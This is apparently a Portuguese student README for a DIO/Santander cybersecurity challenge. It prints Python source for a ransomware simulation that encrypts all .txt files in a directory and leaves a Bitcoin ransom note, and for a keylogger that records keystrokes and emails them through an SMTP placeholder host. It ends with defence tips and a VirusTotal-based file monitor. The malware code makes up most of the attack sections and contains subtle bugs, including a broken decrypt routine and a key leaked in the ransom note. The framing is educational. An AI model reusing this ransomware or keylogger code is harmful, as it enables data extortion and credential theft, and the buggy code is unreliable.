## Arquivo de Script (Bash) – Uso Educacional

Este repositório faz parte de um desafio educacional da DIO.
O arquivo abaixo contém um exemplo de script Bash armazenado em formato `.txt` apenas para fins de estudo:

📄 [script_bash.txt](script_bash.txt)

O conteúdo não possui finalidade maliciosa e serve apenas para demonstração técnica em ambiente controlado.



Desafio DIO- Santander 2025 Cybersegurança — Simulação de Ransomware e Keylogger com Python (Ambiente Virtualizado)

Introdução Técnica — Desafio: Simulação de Ransomware e Keylogger com Python (Ambiente Controlado)

A Simulação de Ransomware e Keylogger com Python propõe a análise dos princípios técnicos por trás de duas classes de software malicioso amplamente utilizadas em cenários de ataque: ransomware, que aplica técnicas de criptografia para bloquear o acesso a dados, e keyloggers, que monitoram eventos de entrada do usuário. Em ambiente virtualizado,  exploraremos conceitos fundamentais, como manipulação de arquivos, aplicação de algoritmos criptográficos fornecidos por bibliotecas seguras e captura de eventos do sistema, sempre de forma limitada e sem potencial de dano real.

Sob uma perspectiva técnica, o desafio enfatiza a compreensão da cadeia de execução típica de ataques, incluindo: enumeração de diretórios, uso restrito de funções de criptografia, rotinas de monitoramento de input e simulação de persistência — tudo implementado com salvaguardas e escopos reduzidos para evitar comportamentos mal-intencionados. O objetivo é desenvolver consciência crítica sobre vetores de ataque, requisitos de mitigação e mecanismos de detecção, nos preparando para atuar de maneira responsável em análises de segurança, engenharia reversa e defesa cibernética.


Simulando um Ransomware
Implementação:python


import os
import base64
from cryptography.fernet import Fernet

def generate_key():
    return Fernet.generate_key()

def encrypt_file(key, file_path):
    f = Fernet(key)
    with open(file_path, 'rb') as file:
        data = file.read()
    encrypted_data = f.encrypt(data)
    with open(file_path, 'wb') as file:
        file.write(encrypted_data)

def decrypt_file(key, file_path):
    f = Fernet(key)
    with open(file_path, 'rb') as file:
        data = file.read()
    decrypted_data = f.decrypt(data)
    with open(file_path, 'wb') as file:
        decrypted_data.write(decrypted_data)

def ransom_simulation(directory):
    key = generate_key()
    for root, _, files in os.walk(directory):
        for file in files:
            if file.endswith('.txt'):
                file_path = os.path.join(root, file)
                encrypt_file(key, file_path)
    
    # Generate ransom note
    with open(os.path.join(directory, 'RANSOM_NOTE.txt'), 'w') as note:
        note.write("Your files have been encrypted.\n")
        note.write(f"Send 0.1 BTC to this address to get the decryption key: {base64.b64encode(key).decode()}")



*Este script simula o comportamento básico de um ransomware.

1-Gera uma chave de criptografia única
2-Percorre um diretório alvo e criptografa todos os arquivos .txt
3-Cria um arquivo de resgate com instruções


Simulando um Keylogger
Implementação:python


import keyboard
import threading
import time
import smtplib
from email.mime.text import MIMEText

class Keylogger:
    def __init__(self):
        self.log = ""
        self.stop_flag = False
        
    def start(self):
        self.thread = threading.Thread(target=self.run)
        self.thread.start()
        
    def stop(self):
        self.stop_flag = True
        
    def run(self):
        while not self.stop_flag:
            event = keyboard.read_event()
            if event.event_type == keyboard.KEY_DOWN:
                self.log += event.name
                
                # Save to file every 50 keys
                if len(self.log) >= 50:
                    self.save_log()
                    
    def save_log(self):
        with open('keylog.txt', 'a') as f:
            f.write(self.log)
        self.send_email(self.log)
        self.log = ""
        
    def send_email(self, content):
        msg = MIMEText(content)
        msg['Subject'] = 'Keylog Data'
        msg['From'] = 'sender@example.com'
        msg['To'] = 'receiver@example.com'
        
        try:
            server = smtplib.SMTP('smtp.example.com')
            server.login('username', 'password')
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Error sending email: {e}")


Este keylogger:

1-Captura todas as teclas pressionadas
2-Salva em arquivo local
3-Envia por e-mail a cada 50 teclas
4-Funciona em segundo plano sem interface

Métodos de Defesa Contra Malwares
Medidas de Prevenção:
Antivírus/Antimalware:

1-Mantenha sempre atualizado
2-Execute varreduras regulares
3-Use soluções com detecção de comportamento


Firewall:

1-Configure regras estritas
2-Monitore conexões não autorizadas
3-Bloqueie portas desnecessárias


Sandboxing:( Ambiente Controlado e seguro ) 

1-Execute arquivos suspeitos em ambientes isolados
2-Use virtualização para testes seguros
3-Monitore comportamento antes de executar em produção
4-Conscientização do Usuário:
5-Treinamentos regulares sobre phishing
6-Identificação de links e anexos suspeitos
7-Boas práticas de senha e acesso


Implementação de Defesa:python


import hashlib
import requests
import subprocess
from watchdog.observers import Observer
from watchdog.events import FileSystemEventHandler

class FileMonitor(FileSystemEventHandler):
    def on_modified(self, event):
        if event.src_path.endswith('.exe'):
            self.scan_file(event.src_path)
            
    def scan_file(self, file_path):
        hash_value = self.calculate_hash(file_path)
        if self.check_virus_total(hash_value):
            print(f"Malicious file detected: {file_path}")
            self.quarantine_file(file_path)
            
    def calculate_hash(self, file_path):
        sha256 = hashlib.sha256()
        with open(file_path, 'rb') as f:
            while chunk := f.read(8192):
                sha256.update(chunk)
        return sha256.hexdigest()
        
    def check_virus_total(self, hash_value):
        api_key = 'YOUR_VIRUSTOTAL_API_KEY'
        url = f'https://www.virustotal.com/vtapi/v2/file/report?apikey={api_key}&resource={hash_value}'
        response = requests.get(url)
        return response.json().get('positives', 0) > 0
        
    def quarantine_file(self, file_path):
        quarantine_dir = '/path/to/quarantine'
        subprocess.run(['mv', file_path, quarantine_dir])



A implementação deste sistema de defesa:

1-Monitora modificações em arquivos executáveis
2-Calcula hash SHA-256 de cada arquivo
3-Consulta VirusTotal API para verificar se é malware
4-Move arquivos suspeitos para quarentena

Espero que este projeto demonstre meu entendimento dos principais tipos de malwares e medidas de defesa.
